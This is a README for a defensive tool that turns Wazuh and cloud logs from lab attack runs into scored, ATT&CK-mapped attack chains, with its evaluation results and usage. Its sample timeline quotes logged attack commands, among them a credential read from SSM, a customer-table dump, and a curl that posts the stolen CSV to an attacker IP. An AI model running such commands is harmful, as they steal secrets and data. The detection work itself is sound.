# chainhunt

A Python CLI that turns thousands of Wazuh events into a few attack chains an analyst can read top to bottom.

- **Input:** one lab run, `data/runs/<run-id>/` (`archives.jsonl.gz`, `alerts.jsonl.gz`, optional `labels.csv`), plus baseline runs of normal traffic.
- **Output:** a terminal timeline, plus a Markdown and an HTML report for each chain.
- **Measured against labels:** recall, precision and alert reduction.

```
attack-002: 7,529 events -> 1,495 signals -> 4 chains, 1 at or above score 25.0   (abbreviated)

Chain 1  score 51.8  2026-12-17 05:10:46 -> 05:45:01 UTC
  stages: initial-access > persistence > privilege-escalation > ... > collection > command-and-control > exfiltration
  05:24:34 lab-app  auth      ssh:failed        x4  Failed password for deploy from 10.20.20.138 ...  [credential-access] 5760 (L5)
  05:25:28 lab-app  auth      ssh:accepted          Accepted password for deploy from 10.20.20.138 ...
  05:26:29 lab-app  auditd    exec:find             find /etc/hostname -exec /bin/bash -c ;  [privilege-escalation] 100122 (L12)
  05:27:31 lab-app  auditd    exec:aws          x5  aws ssm get-parameter --name /lab/postgres/app-password  [credential-access] 100120 (L12)
  05:28:03 lab-data postgres  db:statement          COPY ( SELECT * FROM customers ) TO STDOUT CSV HEADER  [collection] 100131 (L12)
  05:28:23 lab-app  auditd    exec:curl             curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:8080  [exfiltration] 100121 (L12)
  05:30:01 lab-app  zeek_conn conn:tcp          x2  10.20.20.138:8080  [command-and-control] 100140 (L10)   <- the cron beacon
```

Example reports (sanitized): [results/chainhunt/](../results/chainhunt/). Evaluation: [results/chainhunt-evaluation.md](../results/chainhunt-evaluation.md).

## How it works

```
 archives + alerts ─► normalize ─► signals ─► link ─► chains ─► score ─► report / evaluate
   (12 log sources)   one schema    rare or     shared     ≥ 25?
                                    alerted     entities
                                                 within 10 min
```

1. **Normalize** (`parsers.py`). Every log source becomes one `Event`: `ts`, `host`, `principal`, `src_ip`, `dst_ip`, `action`, `obj`, `raw_source`, plus the Wazuh rule and ATT&CK IDs when an alert fired.
   - `ts` is the event's **own** time: CloudTrail `eventTime`, the audit record clock, Zeek `ts`, and so on. It is not when Wazuh read it, because cloud logs arrive 5 to 15 minutes late.
   - Each event also gets a `key`: a fingerprint of the behaviour with the variable parts removed. For example, every `SELECT * FROM customers WHERE id = 42` has the same key.
   - Sources: CloudTrail, VPC Flow Logs, GuardDuty, auditd, sshd/sudo/pam/useradd, Zeek (conn/http/dns/ssl), Postgres, the Juice Shop access log and stderr, osquery, and a generic fallback.
2. **Inventory** (`inventory.py`). One machine has many names: the agent name `lab-app`, the syslog name `ip-10-20-10-16`, the IP `10.20.10.16`, and the instance ID in CloudTrail role sessions. All of them become one host name. Numeric auditd login IDs become user names, learned from `useradd` lines in the same run.
3. **Baseline** (`baseline.py`). This counts how often each behaviour key happened in normal-traffic runs. Rarity is `-log10((count + 1) / (events of that source + 2))`, so a behaviour never seen in about 10,000 events scores about 4.
4. **Signals** (`correlate.py`). An event is kept if any of these hold:
   - it's a GuardDuty finding;
   - its Wazuh alert is level 7 or higher;
   - its alert is level 3 to 6, fires less than twice an hour normally, and the behaviour itself is unusual;
   - the behaviour has rarity 3 or more (seen less than about 1 in 1,000 times).

   Commands started by the monitoring stack or by SSM Run Command (`automation`) don't count on rarity alone, because their timing changes between runs.
5. **Link.** Two signals join the same chain if they share an entity and are at most 10 minutes apart. Entities are a host, a principal, or an IP. An internal IP is turned into its host, so "10.20.20.138 brute-forced lab-app" links to what later happens on and from lab-data.
6. **Score** = 2 × ATT&CK stages + 1.5 × independent sources + 0.5 × the top-5 rarities + 0.3 × the highest alert level. Chains scoring 25 or more are reported.
7. **ATT&CK** (`mitre.py`). Wazuh's own mapping is used first. Events with no rule get a small regex table, using v20 IDs: for example, `COPY customers` maps to T1213 and `curl --data-binary` maps to T1041.

## Results

| Run | Events | Wazuh alerts | Chains | Steps found | Event precision |
|---|---|---|---|---|---|
| attack-001 (before tuning) | 17,603 | 7,083 | 1 | 15/16 | 76% |
| attack-002 (after tuning) | 7,529 | 399 | 1 | 15/16 | 99% |
| 3 baselines, leave-one-out | 70,679 | | **0** | | |

- **Missed:** the SQL injection login bypass. The request is in the access log, but the payload is in the POST body, which nothing records. It looks like a normal login.
- **Precision** means: the share of chain events that fall inside a labelled attack's time span, on a host that attack touched. Setup commands run right before the attack, such as creating the victim user, count as attack-related. That makes this number generous.
- **Alert reduction** means: 7,083 alerts became 1 chain in attack-001, before the Phase 4 tuning. After tuning, 399 alerts became 1 chain.
- **One chain, not two.** The cloud attacks (Stratus) and the host attack chain ended up in one chain: both used the app server's instance role within 10 minutes. For an analyst that's arguably right, because it's one compromised identity, but it's reported as is.

**Calibration:** each baseline was scored against a model built from the other two. The highest normal-traffic chain scored 16.6, and both attack runs scored about 52, so the threshold is 25. With only 4 hours of baseline, anything that runs daily (cron.daily, package updates) is "rare". More baseline data is the main improvement.

## Use

```bash
make chainhunt-venv                      # chainhunt/.venv with pytest + mypy
scripts/make-inventory.sh                # data/inventory.json from AWS (gitignored)
chainhunt/.venv/bin/chainhunt baseline data/runs/baseline-00{1,2,3} -o baseline.json
chainhunt/.venv/bin/chainhunt hunt data/runs/attack-002 --baseline baseline.json --out data/reports
chainhunt/.venv/bin/chainhunt evaluate --baselines data/runs/baseline-00{1,2,3} --attacks data/runs/attack-00{1,2} --out data/reports
make chainhunt-test                      # pytest + mypy --strict
```

Options: `--window` (minutes), `--threshold`, `--min-rarity`, `--all` (show chains below the threshold too), `-v` (every signal group in the terminal, not only key events).

The inventory format is `{"internal_cidrs": [...], "hosts": [{"name", "ips", "instance_id", "aliases"}]}`. Without it, chainhunt still learns agent names and IPs from the events.

## Tests

`tests/fixtures/events.jsonl` holds one real event per log source from attack-002. They were sanitized with `detections/wazuh/tests/sanitize.py`: documentation IPs, AWS's example account, example key IDs, fake instance IDs, and the user renamed to `alice`.
- The 29 tests cover each parser, time handling (including the syslog year rollover), host mapping, linking rules, signal selection and the evaluation math.
- `mypy --strict` passes. There are no runtime dependencies, only the standard library.
